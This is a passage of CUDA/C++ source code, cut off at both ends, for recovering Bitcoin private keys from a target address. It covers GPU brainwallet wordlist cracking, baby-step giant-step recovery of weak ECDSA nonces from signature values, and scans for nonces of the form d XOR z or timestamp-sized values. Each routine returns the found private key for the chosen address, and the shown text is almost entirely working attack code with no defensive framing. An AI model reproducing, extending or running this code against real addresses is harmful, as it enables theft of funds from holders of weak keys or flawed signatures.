        uint8_t pubkey_c[33], h160c[20];
        pubkey_c[0] = y_odd ? 0x03 : 0x02;
        memcpy(pubkey_c + 1, px_bytes, 32);
        brainwallet_hash160(pubkey_c, 33, h160c);
        std::string addr_c = hash160_to_base58check(h160c, 0x00);
        if (addr_c == target_address)
            return brainwallet_from_privkey_hex(target_address, d_hex_candidates[i]);

        // Uncompressed pubkey → hash160 → address
        uint8_t pubkey_u[65], h160u[20];
        pubkey_u[0] = 0x04;
        memcpy(pubkey_u + 1,  px_bytes, 32);
        memcpy(pubkey_u + 33, py_bytes, 32);
        brainwallet_hash160(pubkey_u, 65, h160u);
        std::string addr_u = hash160_to_base58check(h160u, 0x00);
        if (addr_u == target_address)
            return brainwallet_from_privkey_hex(target_address, d_hex_candidates[i]);
    }
    return empty;
}

// ============================================================================
// GPU Brainwallet kernel: one thread per passphrase
// Computes SHA256(phrase) [or SHA256(SHA256(phrase))] → pubkey → hash160
// Compares directly against target_hash160 (precomputed on CPU)
// ============================================================================

__global__ void brainwallet_sha256_kernel(
    const char*     phrases,         // flat buffer (all phrases concatenated)
    const int*      offsets,         // start offset of phrase[i] in phrases[]
    const int*      lengths,         // length of phrase[i]
    int             N,               // total number of phrases
    const uint8_t*  target_hash160,  // 20-byte hash160 of target address (compressed)
    const uint8_t*  target_hash160u, // 20-byte hash160 of target address (uncompressed)
    int             double_hash,     // 0=single SHA256, 1=double SHA256
    KSeqOut*        out)             // found_k = phrase_index+1, d[4] = privkey
{
    int tid = (int)((u64)blockIdx.x * blockDim.x + threadIdx.x);
    if (tid >= N) return;
    if (out->found_k) return;  // already found by another thread

    int   plen   = lengths[tid];
    const char* phrase = phrases + offsets[tid];

    // Step 1: SHA256(phrase) → privkey bytes
    uint8_t d_bytes[32];
    sha256_device((const uint8_t*)phrase, plen, d_bytes);
    if (double_hash) {
        uint8_t d2[32];
        sha256_device(d_bytes, 32, d2);
        for (int i = 0; i < 32; i++) d_bytes[i] = d2[i];
    }

    // Step 2: Parse privkey to fe_d (big-endian bytes → little-endian u64[4])
    fe_d d_fe;
    for (int i = 0; i < 4; i++) {
        u64 w = 0;
        for (int j = 0; j < 8; j++)
            w |= (u64)d_bytes[31 - i*8 - j] << (j * 8);
        d_fe.v[i] = w;
    }
    // Validate: d != 0 and d < N
    if (!d_fe.v[0] && !d_fe.v[1] && !d_fe.v[2] && !d_fe.v[3]) return;
    if (n_ge_n(d_fe)) return;

    // Step 3: P = d * G (full 256-bit scalar mult)
    JacPt_d P = scalar_mult_G_256(d_fe);
    if (P.inf) return;

    // Step 4: Jacobian → affine
    fe_d zi  = fe_inv_d(P.Z);
    fe_d zi2 = fe_mul_d(zi, zi);
    fe_d zi3 = fe_mul_d(zi2, zi);
    fe_d x   = fe_mul_d(P.X, zi2);
    fe_d y   = fe_mul_d(P.Y, zi3);

    // x in big-endian bytes
    uint8_t xb[32], yb[32];
    for (int i = 0; i < 4; i++) {
        u64 wx = x.v[3-i], wy = y.v[3-i];
        for (int j = 0; j < 8; j++) {
            xb[i*8+j] = (uint8_t)(wx >> (56 - j*8));
            yb[i*8+j] = (uint8_t)(wy >> (56 - j*8));
        }
    }
    int y_odd = (int)(y.v[0] & 1ULL);

    // Step 5a: Compressed pubkey → hash160
    uint8_t pubkey_c[33], sha_c[32], h160c[20];
    pubkey_c[0] = y_odd ? 0x03 : 0x02;
    for (int i = 0; i < 32; i++) pubkey_c[1+i] = xb[i];
    sha256_device(pubkey_c, 33, sha_c);
    ripemd160_device(sha_c, 32, h160c);

    // Compare compressed hash160
    bool match_c = true;
    for (int i = 0; i < 20; i++) if (h160c[i] != target_hash160[i]) { match_c = false; break; }

    if (!match_c) {
        // Step 5b: Uncompressed pubkey → hash160
        uint8_t pubkey_u[65], sha_u[32], h160u[20];
        pubkey_u[0] = 0x04;
        for (int i = 0; i < 32; i++) { pubkey_u[1+i] = xb[i]; pubkey_u[33+i] = yb[i]; }
        sha256_device(pubkey_u, 65, sha_u);
        ripemd160_device(sha_u, 32, h160u);

        bool match_u = true;
        for (int i = 0; i < 20; i++) if (h160u[i] != target_hash160u[i]) { match_u = false; break; }
        if (!match_u) return;
    }

    // Found! Atomic store (only first thread to hit wins)
    if (atomicCAS((unsigned long long*)&out->d[0], 0ULL, d_fe.v[0]) == 0ULL) {
        out->d[1]    = d_fe.v[1];
        out->d[2]    = d_fe.v[2];
        out->d[3]    = d_fe.v[3];
        out->found_k = (u32)(tid + 1);
    }
}

// ============================================================================
// cuda_brainwallet_sha256 — host function
// Loads wordlist, launches GPU brainwallet kernel, returns found result.
// double_hash=0: SHA256, double_hash=1: SHA256(SHA256)
// ============================================================================

BrainwalletResult cuda_brainwallet_sha256(
    const std::string& target_address,
    const std::string& wordlist_path,
    int double_hash)
{
    BrainwalletResult empty;

    // Decode target address to hash160 (compressed and uncompressed share the same P2PKH)
    uint8_t target_h160[20], target_h160u[20];
    if (!base58check_to_hash160(target_address, target_h160)) return empty;
    // For P2PKH we can't know compressed vs uncompressed from address alone —
    // pass the same hash160 for both; the kernel will find the match regardless.
    memcpy(target_h160u, target_h160, 20);

    // Load wordlist (max phrase length 119 bytes for our sha256_device buffer)
    std::vector<std::string> phrases;
    {
        std::ifstream ifs(wordlist_path);
        if (!ifs.is_open()) return empty;
        std::string line;
        while (std::getline(ifs, line)) {
            while (!line.empty() && (line.back() == '\r' || line.back() == '\n'))
                line.pop_back();
            if (!line.empty() && (int)line.size() < 120)
                phrases.push_back(line);
        }
    }
    if (phrases.empty()) return empty;

    int N = (int)phrases.size();

    // Build flat phrase buffer + offsets + lengths
    std::vector<char> phrase_buf;
    std::vector<int>  offsets(N), lengths(N);
    for (int i = 0; i < N; i++) {
        offsets[i] = (int)phrase_buf.size();
        lengths[i] = (int)phrases[i].size();
        for (char c : phrases[i]) phrase_buf.push_back(c);
    }
    if (phrase_buf.empty()) phrase_buf.push_back(0);  // avoid zero-size alloc

    // GPU allocations
    char*    d_phrases    = nullptr;
    int*     d_offsets    = nullptr;
    int*     d_lengths    = nullptr;
    uint8_t* d_th160      = nullptr;
    uint8_t* d_th160u     = nullptr;
    KSeqOut* d_out        = nullptr;
    cudaMalloc(&d_phrases, phrase_buf.size());
    cudaMalloc(&d_offsets, (size_t)N * sizeof(int));
    cudaMalloc(&d_lengths, (size_t)N * sizeof(int));
    cudaMalloc(&d_th160,   20);
    cudaMalloc(&d_th160u,  20);
    cudaMalloc(&d_out,     sizeof(KSeqOut));

    cudaMemcpy(d_phrases, phrase_buf.data(), phrase_buf.size(), cudaMemcpyHostToDevice);
    cudaMemcpy(d_offsets, offsets.data(), (size_t)N * sizeof(int), cudaMemcpyHostToDevice);
    cudaMemcpy(d_lengths, lengths.data(), (size_t)N * sizeof(int), cudaMemcpyHostToDevice);
    cudaMemcpy(d_th160,  target_h160,  20, cudaMemcpyHostToDevice);
    cudaMemcpy(d_th160u, target_h160u, 20, cudaMemcpyHostToDevice);
    cudaMemset(d_out, 0, sizeof(KSeqOut));

    int threads = 256;
    int blocks  = (N + threads - 1) / threads;
    brainwallet_sha256_kernel<<<blocks, threads>>>(
        d_phrases, d_offsets, d_lengths, N,
        d_th160, d_th160u, double_hash, d_out);
    cudaDeviceSynchronize();

    KSeqOut h_out;
    cudaMemcpy(&h_out, d_out, sizeof(KSeqOut), cudaMemcpyDeviceToHost);

    cudaFree(d_phrases); cudaFree(d_offsets); cudaFree(d_lengths);
    cudaFree(d_th160);   cudaFree(d_th160u);  cudaFree(d_out);

    if (!h_out.found_k) return empty;

    // Retrieve the matching phrase and verify on CPU
    int idx = (int)h_out.found_k - 1;
    if (idx < 0 || idx >= N) return empty;

    std::string d_hex = le64_to_hex64(h_out.d);
    BrainwalletResult bwr = brainwallet_from_privkey_hex(target_address, d_hex);
    if (!bwr.privkey_hex.empty()) {
        bwr.phrase = phrases[idx];
    }
    return bwr;
}

// ============================================================================
// HOST-SIDE secp256k1 FIELD ARITHMETIC  (for BSGS giant steps on CPU)
// fe_h: little-endian u64[4] in [0,P); same wire layout as fe_d.
// ============================================================================

struct fe_h  { u64 v[4]; };
struct JacPt_h { fe_h X, Y, Z; int inf; };

static const u64 H_P[4]    = { 0xFFFFFFFEFFFFFC2Full, 0xFFFFFFFFFFFFFFFFull,
                                0xFFFFFFFFFFFFFFFFull, 0xFFFFFFFFFFFFFFFFull };
static const u64 H_PM2[4]  = { 0xFFFFFFFEFFFFFC2Dull, 0xFFFFFFFFFFFFFFFFull,
                                0xFFFFFFFFFFFFFFFFull, 0xFFFFFFFFFFFFFFFFull };
// (P+1)/4 mod P — fast sqrt since P ≡ 3 (mod 4)
static const u64 H_PP1D4[4]= { 0xFFFFFFFFBFFFFF0Cull, 0xFFFFFFFFFFFFFFFFull,
                                0xFFFFFFFFFFFFFFFFull, 0x3FFFFFFFFFFFFFFFull };
static const u64 H_N[4]    = { 0xBFD25E8CD0364141ull, 0xBAAEDCE6AF48A03Bull,
                                0xFFFFFFFFFFFFFFFEull, 0xFFFFFFFFFFFFFFFFull };
static const u64 H_NM2[4]  = { 0xBFD25E8CD036413Full, 0xBAAEDCE6AF48A03Bull,
                                0xFFFFFFFFFFFFFFFEull, 0xFFFFFFFFFFFFFFFFull };
static const u64 H_RN[4]   = { 0x402DA1732FC9BEBFull, 0x4551231950B75FC4ull,
                                0x0000000000000001ull, 0ull };  // 2^256 mod N
static const u64 H_GX[4]   = { 0x59F2815B16F81798ull, 0x029BFCDB2DCE28D9ull,
                                0x55A06295CE870B07ull, 0x79BE667EF9DCBBACull };
static const u64 H_GY[4]   = { 0x9C47D08FFB10D4B8ull, 0xFD17B448A6855419ull,
                                0x5DA4FBFC0E1108A8ull, 0x483ADA7726A3C465ull };

// Reusable constants
static const fe_h FEH_ONE  = {{1,0,0,0}};
static const fe_h FEH_ZERO = {{0,0,0,0}};
static const fe_h FEH_P    = {{H_P[0],H_P[1],H_P[2],H_P[3]}};

static inline bool feh_ge_p(const fe_h& a) {
    if (a.v[3]!=H_P[3]) return a.v[3]>H_P[3];
    if (a.v[2]!=H_P[2]) return a.v[2]>H_P[2];
    if (a.v[1]!=H_P[1]) return a.v[1]>H_P[1];
    return a.v[0]>=H_P[0];
}
static inline fe_h feh_reduce(fe_h a) {
    if (feh_ge_p(a)) {
        u128 borrow=0;
        for(int i=0;i<4;i++){u128 d=(u128)a.v[i]-H_P[i]-borrow;a.v[i]=(u64)d;borrow=(d>>64)?1:0;}
    }
    return a;
}
static inline fe_h feh_add(const fe_h& a,const fe_h& b){
    fe_h r; u128 c=0;
    for(int i=0;i<4;i++){c+=(u128)a.v[i]+b.v[i];r.v[i]=(u64)c;c>>=64;}
    if(c){
        u128 acc=(u128)r.v[0]+SECP_C; r.v[0]=(u64)acc; acc>>=64;
        for(int i=1;i<4;i++){acc+=r.v[i];r.v[i]=(u64)acc;acc>>=64;}
        return r;
    }
    return feh_reduce(r);
}
static inline fe_h feh_sub(const fe_h& a,const fe_h& b){
    fe_h r; u128 borrow=0;
    for(int i=0;i<4;i++){u128 d=(u128)a.v[i]-b.v[i]-borrow;r.v[i]=(u64)d;borrow=(d>>64)?1:0;}
    if(borrow){u128 c=0;for(int i=0;i<4;i++){c+=(u128)r.v[i]+H_P[i];r.v[i]=(u64)c;c>>=64;}}
    return r;
}
static inline fe_h feh_dbl(const fe_h& a){ return feh_add(a,a); }
static inline fe_h feh_mul(const fe_h& a,const fe_h& b){
    u64 p[8]={};
    for(int i=0;i<4;i++){u64 carry=0;for(int j=0;j<4;j++){u128 prod=(u128)a.v[i]*b.v[j]+p[i+j]+carry;p[i+j]=(u64)prod;carry=(u64)(prod>>64);}p[i+4]+=carry;}
    u64 lo[4]={p[0],p[1],p[2],p[3]},hi[4]={p[4],p[5],p[6],p[7]};
    u128 acc=0; u64 r5[5];
    for(int i=0;i<4;i++){acc+=(u128)lo[i]+(u128)hi[i]*SECP_C;r5[i]=(u64)acc;acc>>=64;}
    r5[4]=(u64)acc;
    acc=(u128)r5[0]+(u128)r5[4]*SECP_C; r5[0]=(u64)acc; acc>>=64;
    acc+=r5[1]; r5[1]=(u64)acc; acc>>=64;
    acc+=r5[2]; r5[2]=(u64)acc; acc>>=64;
    acc+=r5[3]; r5[3]=(u64)acc; acc>>=64;
    if(acc){acc=(u128)r5[0]+acc*SECP_C; r5[0]=(u64)acc;}
    fe_h res={{r5[0],r5[1],r5[2],r5[3]}}; return feh_reduce(res);
}
static fe_h feh_pow(fe_h base, const u64 exp[4]){
    fe_h result={{1,0,0,0}};
    for(int i=0;i<4;i++){u64 w=exp[i];
        for(int bit=0;bit<64;bit++,w>>=1){
            if(w&1ULL) result=feh_mul(result,base);
            base=feh_mul(base,base);
        }
    }
    return result;
}
static inline fe_h feh_inv(const fe_h& a){ return feh_pow(a,H_PM2); }
static inline fe_h feh_sqrt(const fe_h& a){ return feh_pow(a,H_PP1D4); }

// mod-N arithmetic (for key recovery d = (s*k - z)*r^{-1} mod N)
static inline bool fenh_ge_n(const fe_h& a){
    if(a.v[3]!=H_N[3]) return a.v[3]>H_N[3];
    if(a.v[2]!=H_N[2]) return a.v[2]>H_N[2];
    if(a.v[1]!=H_N[1]) return a.v[1]>H_N[1];
    return a.v[0]>=H_N[0];
}
static inline fe_h fenh_reduce(fe_h a){
    if(fenh_ge_n(a)){
        u128 borrow=0;
        for(int i=0;i<4;i++){u128 d=(u128)a.v[i]-H_N[i]-borrow;a.v[i]=(u64)d;borrow=(d>>64)?1:0;}
    }
    return a;
}
static inline fe_h fenh_add(const fe_h& a,const fe_h& b){
    fe_h r; u128 c=0;
    for(int i=0;i<4;i++){c+=(u128)a.v[i]+b.v[i];r.v[i]=(u64)c;c>>=64;}
    return fenh_reduce(r);
}
static inline fe_h fenh_sub(const fe_h& a,const fe_h& b){
    fe_h r; u128 borrow=0;
    for(int i=0;i<4;i++){u128 d=(u128)a.v[i]-b.v[i]-borrow;r.v[i]=(u64)d;borrow=(d>>64)?1:0;}
    if(borrow){u128 c=0;for(int i=0;i<4;i++){c+=(u128)r.v[i]+H_N[i];r.v[i]=(u64)c;c>>=64;}}
    return r;
}
static fe_h fenh_mul(const fe_h& a, const fe_h& b) {
    // Row-wise 4×4 schoolbook (avoids u128 column-overflow)
    u64 p[8]={};
    for(int i=0;i<4;i++){u64 cy=0;for(int j=0;j<4;j++){u128 prod=(u128)a.v[i]*b.v[j]+p[i+j]+cy;p[i+j]=(u64)prod;cy=(u64)(prod>>64);}p[i+4]+=cy;}
    // First reduction: q = p[4..7]*H_RN + p[0..3]
    u64 q[8]={};
    for(int i=0;i<4;i++){u64 cy=0;for(int j=0;j<4;j++){u128 prod=(u128)p[i+4]*H_RN[j]+q[i+j]+cy;q[i+j]=(u64)prod;cy=(u64)(prod>>64);}q[i+4]+=cy;}
    u128 c=0; for(int i=0;i<4;i++){c+=(u128)q[i]+p[i];q[i]=(u64)c;c>>=64;}
    for(int i=4;i<8;i++){c+=(u128)q[i];q[i]=(u64)c;c>>=64;}
    // Second reduction: r2 = q[4..7]*H_RN + q[0..3]
    u64 r2[8]={};
    for(int i=0;i<4;i++){u64 cy=0;for(int j=0;j<4;j++){u128 prod=(u128)q[i+4]*H_RN[j]+r2[i+j]+cy;r2[i+j]=(u64)prod;cy=(u64)(prod>>64);}r2[i+4]+=cy;}
    c=0; for(int i=0;i<4;i++){c+=(u128)r2[i]+q[i];r2[i]=(u64)c;c>>=64;}
    for(int i=4;i<8;i++){c+=(u128)r2[i];r2[i]=(u64)c;c>>=64;}
    // Third reduction: r2[4] * H_RN (r2[5..7] == 0 since r2[4] <= 16)
    {u64 h=r2[4];if(h){u128 acc=(u128)r2[0]+(u128)h*H_RN[0];r2[0]=(u64)acc;acc>>=64;acc+=r2[1]+(u128)h*H_RN[1];r2[1]=(u64)acc;acc>>=64;acc+=r2[2]+(u128)h*H_RN[2];r2[2]=(u64)acc;acc>>=64;acc+=r2[3];r2[3]=(u64)acc;acc>>=64;if(acc){acc=(u128)r2[0]+H_RN[0];r2[0]=(u64)acc;acc>>=64;acc+=r2[1]+H_RN[1];r2[1]=(u64)acc;acc>>=64;acc+=r2[2]+H_RN[2];r2[2]=(u64)acc;acc>>=64;acc+=r2[3];r2[3]=(u64)acc;}}}
    fe_h res={{r2[0],r2[1],r2[2],r2[3]}};
    res=fenh_reduce(res); res=fenh_reduce(res);
    return res;
}
static fe_h fenh_inv(const fe_h& a){
    fe_h result={{1,0,0,0}},base=a;
    for(int i=0;i<4;i++){u64 w=H_NM2[i];
        for(int bit=0;bit<64;bit++,w>>=1){
            if(w&1ULL) result=fenh_mul(result,base);
            base=fenh_mul(base,base);
        }
    }
    return result;
}

// Jacobian EC arithmetic over secp256k1 (host-side mirror of device functions)
static JacPt_h jach_double(const JacPt_h& A){
    JacPt_h R; R.inf=1;
    if(A.inf) return R;
    fe_h X2=feh_mul(A.X,A.X);
    fe_h W =feh_add(feh_dbl(X2),X2);
    fe_h Y2=feh_mul(A.Y,A.Y);
    fe_h S =feh_dbl(feh_dbl(feh_mul(A.X,Y2)));
    fe_h B8=feh_dbl(feh_dbl(feh_dbl(feh_mul(Y2,Y2))));
    fe_h W2=feh_mul(W,W);
    R.X=feh_sub(W2,feh_dbl(S));
    R.Y=feh_sub(feh_mul(W,feh_sub(S,R.X)),B8);
    R.Z=feh_dbl(feh_mul(A.Y,A.Z));
    R.inf=0;
    return R;
}
static JacPt_h jach_add_affine(const JacPt_h& P,const fe_h& qx,const fe_h& qy){
    JacPt_h R; R.inf=1;
    if(P.inf){R.X=qx;R.Y=qy;R.Z=FEH_ONE;R.inf=0;return R;}
    fe_h Z2=feh_mul(P.Z,P.Z);
    fe_h U2=feh_mul(qx,Z2);
    fe_h S2=feh_mul(qy,feh_mul(Z2,P.Z));
    fe_h H =feh_sub(U2,P.X);
    fe_h Rv=feh_sub(S2,P.Y);
    bool Hz=!(H.v[0]|H.v[1]|H.v[2]|H.v[3]);
    bool Rz=!(Rv.v[0]|Rv.v[1]|Rv.v[2]|Rv.v[3]);
    if(Hz){if(Rz) return jach_double(P); return R;}
    fe_h H2=feh_mul(H,H);
    fe_h H3=feh_mul(H2,H);
    fe_h U1H2=feh_mul(P.X,H2);
    R.X=feh_sub(feh_sub(feh_mul(Rv,Rv),H3),feh_dbl(U1H2));
    R.Y=feh_sub(feh_mul(Rv,feh_sub(U1H2,R.X)),feh_mul(P.Y,H3));
    R.Z=feh_mul(H,P.Z);
    R.inf=0;
    return R;
}
// Scalar mult on CPU: scalar_le[0]=LSB, scalar_le[3]=MSB
static JacPt_h jach_scalar_mult_g(const u64 scalar_le[4]){
    JacPt_h R; R.inf=1;
    const fe_h Gx={{H_GX[0],H_GX[1],H_GX[2],H_GX[3]}};
    const fe_h Gy={{H_GY[0],H_GY[1],H_GY[2],H_GY[3]}};
    for(int i=3;i>=0;i--){
        u64 w=scalar_le[i];
        for(int bit=63;bit>=0;bit--){
            if(!R.inf) R=jach_double(R);
            if((w>>bit)&1ULL) R=jach_add_affine(R,Gx,Gy);
        }
    }
    return R;
}
// Decompress x → affine point; y_parity=0→even, 1→odd; returns inf=1 on failure
static JacPt_h jach_decompress(const fe_h& rx,int y_parity){
    JacPt_h R; R.inf=1;
    fe_h x3=feh_mul(feh_mul(rx,rx),rx);
    fe_h rhs=feh_add(x3,fe_h{{7,0,0,0}});
    fe_h y=feh_sqrt(rhs);
    fe_h y2=feh_mul(y,y);
    if(y2.v[0]!=rhs.v[0]||y2.v[1]!=rhs.v[1]||y2.v[2]!=rhs.v[2]||y2.v[3]!=rhs.v[3]) return R;
    if((int)(y.v[0]&1)!=y_parity) y=feh_sub(FEH_P,y);
    R.X=rx; R.Y=y; R.Z=FEH_ONE; R.inf=0;
    return R;
}
// Parse big-endian uint32[8] into fe_h (same mapping as device be32_to_le64)
static void be32_to_feh(const uint32_t be[8],fe_h& out){
    for(int i=0;i<4;i++) out.v[i]=((u64)be[6-i*2]<<32)|(u64)be[7-i*2];
}

// ============================================================================
// GPU baby step kernel: thread j computes j*G → affine-x lower-64-bit fp
// xs_out[j-1] = lower 64 bits of affine x of j*G (j ∈ [1, m])
// ============================================================================
__global__ void bsgs_baby_kernel(u32 m, u64* xs_out) {
    u32 j = (u32)((u64)blockIdx.x * blockDim.x + threadIdx.x) + 1u;
    if (j > m) return;
    JacPt_d P = scalar_mult_G_u32(j);
    if (P.inf) { xs_out[j-1] = 0ULL; return; }
    fe_d Zi  = fe_inv_d(P.Z);
    fe_d Zi2 = fe_mul_d(Zi, Zi);
    fe_d ax  = fe_mul_d(P.X, Zi2);
    xs_out[j-1] = ax.v[0];   // lower 64 bits of affine x = fingerprint
}

// ============================================================================
// cuda_bsgs_weak_r — BSGS ECDLP for WEAK_R nonce recovery
// Searches k ∈ [1, m²] where m = 2^baby_bits (default 18, max 18).
// GPU: m baby steps j*G → x-fingerprints.
// CPU: m giant steps R - i*(m*G) with Montgomery batch inversion (B=512).
// ============================================================================
BrainwalletResult cuda_bsgs_weak_r(
    const std::string& target_address,
    const std::string& r_hex,
    const std::string& s_hex,
    const std::string& z_hex,
    int baby_bits)
{
    BrainwalletResult empty;
    if (r_hex.size()!=64||s_hex.size()!=64||z_hex.size()!=64) return empty;

    uint32_t r_be[8],s_be[8],z_be[8];
    if (!hex64_to_be32(r_hex,r_be)||!hex64_to_be32(s_hex,s_be)||!hex64_to_be32(z_hex,z_be))
        return empty;

    fe_h r_fe,s_fe,z_fe;
    be32_to_feh(r_be,r_fe);
    be32_to_feh(s_be,s_fe);
    be32_to_feh(z_be,z_fe);

    if (baby_bits<1)  baby_bits=1;
    if (baby_bits>18) baby_bits=18;
    u32 m = 1u << baby_bits;

    // ── GPU baby steps ───────────────────────────────────────────────────────
    u64* d_xs = nullptr;
    cudaMalloc(&d_xs,(size_t)m*sizeof(u64));
    cudaMemset(d_xs,0,(size_t)m*sizeof(u64));
    {   int thr=256, blk=((int)m+thr-1)/thr;
        bsgs_baby_kernel<<<blk,thr>>>(m,d_xs);
        cudaDeviceSynchronize(); }
    std::vector<u64> h_xs(m);
    cudaMemcpy(h_xs.data(),d_xs,(size_t)m*sizeof(u64),cudaMemcpyDeviceToHost);
    cudaFree(d_xs);

    // Build sorted table: (fingerprint, j) — j is 1-indexed
    struct BabyEntry { u64 fp; u32 j; };
    std::vector<BabyEntry> bstable(m);
    for (u32 jj=0;jj<m;jj++) bstable[jj]={h_xs[jj],jj+1};
    std::sort(bstable.begin(),bstable.end(),
              [](const BabyEntry& a,const BabyEntry& b){return a.fp<b.fp;});

    // ── CPU giant step setup ─────────────────────────────────────────────────
    // S = m*G (one scalar mult)
    u64 m_sc[4]={(u64)m,0,0,0};
    JacPt_h S_jac=jach_scalar_mult_g(m_sc);
    if (S_jac.inf) return empty;
    // Normalize S to affine
    {   fe_h Zi=feh_inv(S_jac.Z); fe_h Zi2=feh_mul(Zi,Zi); fe_h Zi3=feh_mul(Zi2,Zi);
        S_jac.X=feh_mul(S_jac.X,Zi2);
        S_jac.Y=feh_mul(S_jac.Y,Zi3);
        S_jac.Z=FEH_ONE; }
    fe_h neg_Sy = feh_sub(FEH_P,S_jac.Y);   // -S (negate y)
    fe_h r_inv  = fenh_inv(r_fe);            // r^{N-2} mod N (one-time cost)

    // Key recovery: d = (s*k - z)*r^{-1} mod N; verify d*G == target
    auto try_recover=[&](u64 k_val)->BrainwalletResult{
        fe_h k_fe={{k_val,0,0,0}};
        fe_h sk   =fenh_mul(s_fe,k_fe);
        fe_h sk_z =fenh_sub(sk,z_fe);
        fe_h d_fe =fenh_mul(sk_z,r_inv);
        if(!(d_fe.v[0]|d_fe.v[1]|d_fe.v[2]|d_fe.v[3])) return {};
        std::string d_hex=le64_to_hex64(d_fe.v);
        return brainwallet_from_privkey_hex(target_address,d_hex);
    };

    // ── Giant steps for both Y-parities of R ─────────────────────────────────
    constexpr int BATCH=512;
    for (int y_par=0;y_par<2;y_par++){
        JacPt_h T_cur=jach_decompress(r_fe,y_par);
        if (T_cur.inf) continue;

        for (u32 i_start=0;i_start<m;i_start+=(u32)BATCH){
            int B=(int)std::min((u32)BATCH,m-i_start);

            // Accumulate B Jacobian points: T_cur, T_cur+(-S), ...
            std::vector<JacPt_h> batch((size_t)B);
            batch[0]=T_cur;
            for(int j=1;j<B;j++) batch[j]=jach_add_affine(batch[j-1],S_jac.X,neg_Sy);

            // Montgomery batch inversion of Z coordinates
            // Forward: zprod[j] = Z[0]*...*Z[j]
            std::vector<fe_h> zprod((size_t)B), zinv((size_t)B);
            zprod[0]=batch[0].inf ? FEH_ONE : batch[0].Z;
            for(int j=1;j<B;j++)
                zprod[j]=batch[j].inf ? zprod[j-1] : feh_mul(zprod[j-1],batch[j].Z);
            // Back: acc = (Z[0]*...*Z[B-1])^{-1}
            fe_h acc=feh_inv(zprod[B-1]);
            for(int j=B-1;j>=1;j--){
                if(batch[j].inf){zinv[j]=FEH_ZERO;continue;}
                zinv[j]=feh_mul(acc,zprod[j-1]);
                acc=feh_mul(acc,batch[j].Z);
            }
            zinv[0]=batch[0].inf ? FEH_ZERO : acc;

            // Check fingerprints in baby table
            for(int j=0;j<B;j++){
                if(batch[j].inf) continue;
                fe_h zi2=feh_mul(zinv[j],zinv[j]);
                fe_h ax =feh_mul(batch[j].X,zi2);
                u64  fp =ax.v[0];
                auto lo=std::lower_bound(bstable.begin(),bstable.end(),BabyEntry{fp,0u},
                                         [](const BabyEntry& a,const BabyEntry& b){return a.fp<b.fp;});
                for(auto it=lo;it!=bstable.end()&&it->fp==fp;++it){
                    u64 k_val=(u64)(i_start+(u32)j)*(u64)m+(u64)it->j;
                    if(!k_val) continue;
                    BrainwalletResult res=try_recover(k_val);
                    if(!res.privkey_hex.empty()) return res;
                }
            }

            // Advance T_cur = batch[B-1] + (-S) for next batch
            if(i_start+(u32)B<m){
                if(!batch[B-1].inf&&(zinv[B-1].v[0]||zinv[B-1].v[1]||
                                     zinv[B-1].v[2]||zinv[B-1].v[3])){
                    fe_h zi2=feh_mul(zinv[B-1],zinv[B-1]);
                    fe_h zi3=feh_mul(zi2,zinv[B-1]);
                    JacPt_h last={feh_mul(batch[B-1].X,zi2),
                                  feh_mul(batch[B-1].Y,zi3),FEH_ONE,0};
                    T_cur=jach_add_affine(last,S_jac.X,neg_Sy);
                } else {
                    T_cur=jach_add_affine(batch[B-1],S_jac.X,neg_Sy);
                }
            }
        }
    }
    return empty;
}

// ============================================================================
// K_XOR_Z: algebraic check for nonce k = d XOR z  (no EC mult required)
// For small d (d_small < 2^32): k.v[0] = d_small ^ z.v[0]; k.v[1..3] = z.v[1..3]
// Condition: s*k - r*d - z ≡ 0 (mod N)
// ============================================================================
__global__ void k_xor_z_kernel(fe_d r, fe_d s, fe_d z, u32 max_d, KSeqOut* out)
{
    u32 d_small = (u32)((u64)blockIdx.x * blockDim.x + threadIdx.x) + 1u;
    if (d_small > max_d) return;
    if (out->d[0] || out->d[1] || out->d[2] || out->d[3]) return;

    // k = d XOR z (d is small, upper limbs unchanged)
    fe_d k_fe = {{(u64)d_small ^ z.v[0], z.v[1], z.v[2], z.v[3]}};
    k_fe = n_reduce(k_fe);  // ensure k_fe < N

    fe_d d_fe = {{(u64)d_small, 0, 0, 0}};

    // Check: s*k - r*d - z ≡ 0 (mod N)
    fe_d lhs = n_sub_d(n_sub_d(n_mul_d(s, k_fe), n_mul_d(r, d_fe)), z);
    if (lhs.v[0] || lhs.v[1] || lhs.v[2] || lhs.v[3]) return;

    // Store candidate d (private key = d_small)
    if (atomicCAS((unsigned long long*)&out->d[0], 0ULL, (unsigned long long)d_small) == 0ULL) {
        out->d[1]    = 0;
        out->d[2]    = 0;
        out->d[3]    = 0;
        out->found_k = d_small;
    }
}

BrainwalletResult cuda_k_xor_z(
    const std::string& target_address,
    const std::string& r_hex,
    const std::string& s_hex,
    const std::string& z_hex,
    uint32_t max_d)
{
    BrainwalletResult empty;
    if (r_hex.size()!=64 || s_hex.size()!=64 || z_hex.size()!=64) return empty;

    uint32_t r_be[8], s_be[8], z_be[8];
    if (!hex64_to_be32(r_hex, r_be)) return empty;
    if (!hex64_to_be32(s_hex, s_be)) return empty;
    if (!hex64_to_be32(z_hex, z_be)) return empty;

    fe_d r_fe, s_fe, z_fe;
    be32_to_le64(r_be, r_fe);
    be32_to_le64(s_be, s_fe);
    be32_to_le64(z_be, z_fe);

    KSeqOut* d_out = nullptr;
    cudaMalloc(&d_out, sizeof(KSeqOut));
    cudaMemset(d_out, 0, sizeof(KSeqOut));

    uint32_t threads = 256;
    uint32_t blocks  = (max_d + threads - 1) / threads;
    k_xor_z_kernel<<<blocks, threads>>>(r_fe, s_fe, z_fe, max_d, d_out);
    cudaDeviceSynchronize();

    KSeqOut h_out;
    cudaMemcpy(&h_out, d_out, sizeof(KSeqOut), cudaMemcpyDeviceToHost);
    cudaFree(d_out);

    if (!h_out.d[0] && !h_out.d[1] && !h_out.d[2] && !h_out.d[3]) return empty;

    std::string d_hex = le64_to_hex64(h_out.d);
    return brainwallet_from_privkey_hex(target_address, d_hex);
}

// ============================================================================
// K_TIMESTAMP: scan k ∈ [1, 2^32-1] in batches of 2^24 (Unix timestamp nonce)
// Uses a new kernel with k_base offset so we stay in the 32-bit k range.
// ============================================================================
__global__ void k_seq_offset_kernel(fe_d r, fe_d s, fe_d z, fe_d r_inv,
                                     u64 k_base, u32 count, KSeqOut* out)
{
    u32 idx = (u32)((u64)blockIdx.x * blockDim.x + threadIdx.x);
    if (idx >= count) return;
    if (out->d[0] || out->d[1] || out->d[2] || out->d[3]) return;

    u64 k64 = k_base + (u64)idx;
    if (k64 == 0 || k64 > 0xFFFFFFFFULL) return;

    u32 k = (u32)k64;
    JacPt_d P = scalar_mult_G_u32(k);
